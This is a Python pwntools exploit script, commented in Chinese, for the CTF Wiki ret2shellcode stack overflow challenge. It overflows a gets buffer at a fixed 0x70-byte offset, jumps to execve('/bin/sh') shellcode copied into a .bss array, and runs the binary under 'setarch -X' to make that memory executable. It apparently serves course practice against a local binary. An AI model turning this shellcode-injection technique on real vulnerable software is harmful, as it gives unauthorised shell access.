#!/usr/bin/env python3
"""阶段 2：ret2shellcode 本地复现脚本（仅针对课程 CTF Wiki 题目）。

题目来源：
    https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2shellcode/ret2shellcode-example
    SHA-256: ef0b9645c0c5609d88865f831bf2deeb3ab96348ef48fe369f14c8725b17152d

关键常量来自本仓库 cases/ret2shellcode/analysis.md：
    - char buf[100] 位于 ebp-0x6c；gets 写入 [esp+0x1c]（即 ebp-0x6c）
    - 返回地址位于 ebp+4，覆盖距离为 0x6c + 4 = 0x70
    - buf2 是 .bss 中的 100 字节全局数组，地址 0x0804a080
    - main 用 strncpy(buf2, buf, 100) 把前 100 字节复制到 buf2

执行权限说明：
    该二进制的 PT_GNU_STACK 为 RWE，但 .bss 所在 LOAD 段在 ELF 头中是 RW。
    Linux >= 5.8 不再因“可执行栈”给整个进程设置 READ_IMPLIES_EXEC，因此
    直接运行时 buf2 是 rw-p（不可执行），课件中的 buf2 跳转会触发 NX。
    默认用 `setarch i386 -X` 启动，仅对本题进程恢复 READ_IMPLIES_EXEC，
    使 buf2 变为 rwxp，复现课件的执行条件；`--direct` 可直接运行以观察
    现代内核下的 NX 失败现象。两者都不修改系统全局配置。

本脚本只启动本地题目进程，不连接任何外部服务。
"""

from __future__ import annotations

import argparse
import shutil
import sys
from pathlib import Path

from pwn import ELF, asm, context, p32, process, shellcraft

CASE_DIR = Path(__file__).resolve().parent
DEFAULT_TARGET = CASE_DIR / "target" / "ret2shellcode"

# --- 题目常量（来源见模块文档与 analysis.md） ---
BUF_TO_SAVED_EBP = 0x6C  # gets 缓冲区到保存的 ebp
RET_OFFSET = BUF_TO_SAVED_EBP + 4  # 覆盖到 main 返回地址 = 0x70
BUF2_ADDR = 0x0804A080  # .bss 中的全局数组 buf2
COPY_LEN = 0x64  # strncpy(buf2, buf, 100) 的复制长度
SETARCH_CMD = ["setarch", "i386", "-X"]  # 仅对该进程设置 READ_IMPLIES_EXEC


def build_shellcode() -> bytes:
    """生成 i386 的 execve('/bin/sh') shellcode。"""
    return asm(shellcraft.sh())


def build_payload(shellcode: bytes) -> bytes:
    """构造真正发送的原始字节，并检查能否被 strncpy 完整复制。"""
    if len(shellcode) > COPY_LEN:
        raise ValueError(
            f"shellcode 长度 {len(shellcode)} 超过 strncpy 的 {COPY_LEN} 字节"
        )
    if b"\x00" in shellcode or b"\n" in shellcode:
        raise ValueError("shellcode 含 NUL 或换行，会被 strncpy/gets 截断")
    if RET_OFFSET < len(shellcode):
        raise ValueError("shellcode 长度超过覆盖返回地址所需偏移")
    return shellcode.ljust(RET_OFFSET, b"A") + p32(BUF2_ADDR)


def wait_for(io, needle: bytes, timeout: float, what: str) -> bool:
    """等待指定输出，区分超时、EOF 与其他异常，避免直接抛 traceback。"""
    try:
        data = io.recvuntil(needle, timeout=timeout)
    except EOFError:
        print(f"[!] 进程在等待{what}时意外结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 等待{what}时出错：{exc}", file=sys.stderr)
        return False
    if needle not in data:
        print(f"[!] 等待{what}超时（{timeout}s）", file=sys.stderr)
        return False
    return True


def run_check(io, timeout: float) -> bool:
    """向 shellcode 启动的 shell 发送可观察的命令，并核对输出。"""
    marker = b"STAGE2_OK_42"
    try:
        # --direct 模式下进程可能在发送前就因 NX 崩溃，sendline 也可能抛 EOFError。
        io.sendline(b"echo STAGE2_OK_$((40 + 2))")
        out = io.recvuntil(marker, timeout=timeout)
    except EOFError:
        print("[!] shell 在返回标记前结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 读取 shell 输出时出错：{exc}", file=sys.stderr)
        return False
    if marker not in out:
        print(f"[!] 未在 {timeout}s 内看到 {marker.decode()}", file=sys.stderr)
        return False
    io.sendline(b"exit")
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2shellcode 本地复现（阶段 2）")
    parser.add_argument(
        "--target",
        type=Path,
        default=DEFAULT_TARGET,
        help=f"题目二进制路径（默认：{DEFAULT_TARGET}）",
    )
    parser.add_argument(
        "--check",
        action="store_true",
        help="非交互模式：在 shellcode 启动的 shell 中执行 echo 并核对标记",
    )
    parser.add_argument(
        "--timeout", type=float, default=5.0, help="接收输出超时秒数（默认 5）"
    )
    parser.add_argument(
        "--direct",
        action="store_true",
        help="不使用 setarch -X 直接运行；现代内核下 buf2 为 NX，预期失败",
    )
    args = parser.parse_args()

    target = args.target.resolve()
    if not target.is_file():
        print(f"[!] 未找到题目文件：{target}", file=sys.stderr)
        print(
            "[!] 请按 analysis.md 的“题目获取”一节下载，并核对 SHA-256。",
            file=sys.stderr,
        )
        return 2

    try:
        context.binary = ELF(str(target), checksec=False)
    except Exception as exc:
        print(f"[!] 无法解析 ELF：{exc}", file=sys.stderr)
        return 2
    context.log_level = "info"
    if context.binary.arch != "i386":
        print(f"[!] 预期 i386，实际为 {context.binary.arch}", file=sys.stderr)
        return 2

    if not args.direct and shutil.which("setarch") is None:
        print("[!] 未找到 setarch；可用 --direct 直接运行（现代内核下预期失败）",
              file=sys.stderr)
        return 2

    try:
        shellcode = build_shellcode()
        payload = build_payload(shellcode)
    except Exception as exc:
        print(f"[!] 构造 payload 失败：{exc}", file=sys.stderr)
        return 2

    cmd = [str(target)] if args.direct else SETARCH_CMD + [str(target)]
    print(f"[*] shellcode 长度：{len(shellcode)} 字节")
    print(f"[*] payload 长度：{len(payload)} 字节，目标地址：{BUF2_ADDR:#x}")
    print(f"[*] 启动方式：{'直接运行' if args.direct else 'setarch i386 -X'}")

    try:
        io = process(cmd)
    except Exception as exc:
        print(f"[!] 启动本地题目进程失败：{exc}", file=sys.stderr)
        return 1

    try:
        if not wait_for(io, b"No system for you this time", args.timeout, "题目 banner"):
            return 1
        try:
            io.sendline(payload)
        except EOFError:
            print("[!] 发送 payload 时进程已结束（EOF）", file=sys.stderr)
            return 1

        if args.check:
            # printf("bye bye ~") 在 gets/strncpy 之后，收到它说明 buf2 已写入。
            if not wait_for(io, b"bye bye ~", args.timeout, "strncpy 之后的输出"):
                return 1
            if run_check(io, args.timeout):
                print("[+] 验证通过：shellcode 进程执行了 echo STAGE2_OK_42")
                return 0
            print(
                "[!] 验证失败：未确认 shellcode 启动了 shell"
                + ("（--direct 模式下这是现代内核的 NX 预期结果）" if args.direct else ""),
                file=sys.stderr,
            )
            return 1

        io.interactive()
        return 0
    finally:
        io.close()


if __name__ == "__main__":
    raise SystemExit(main())
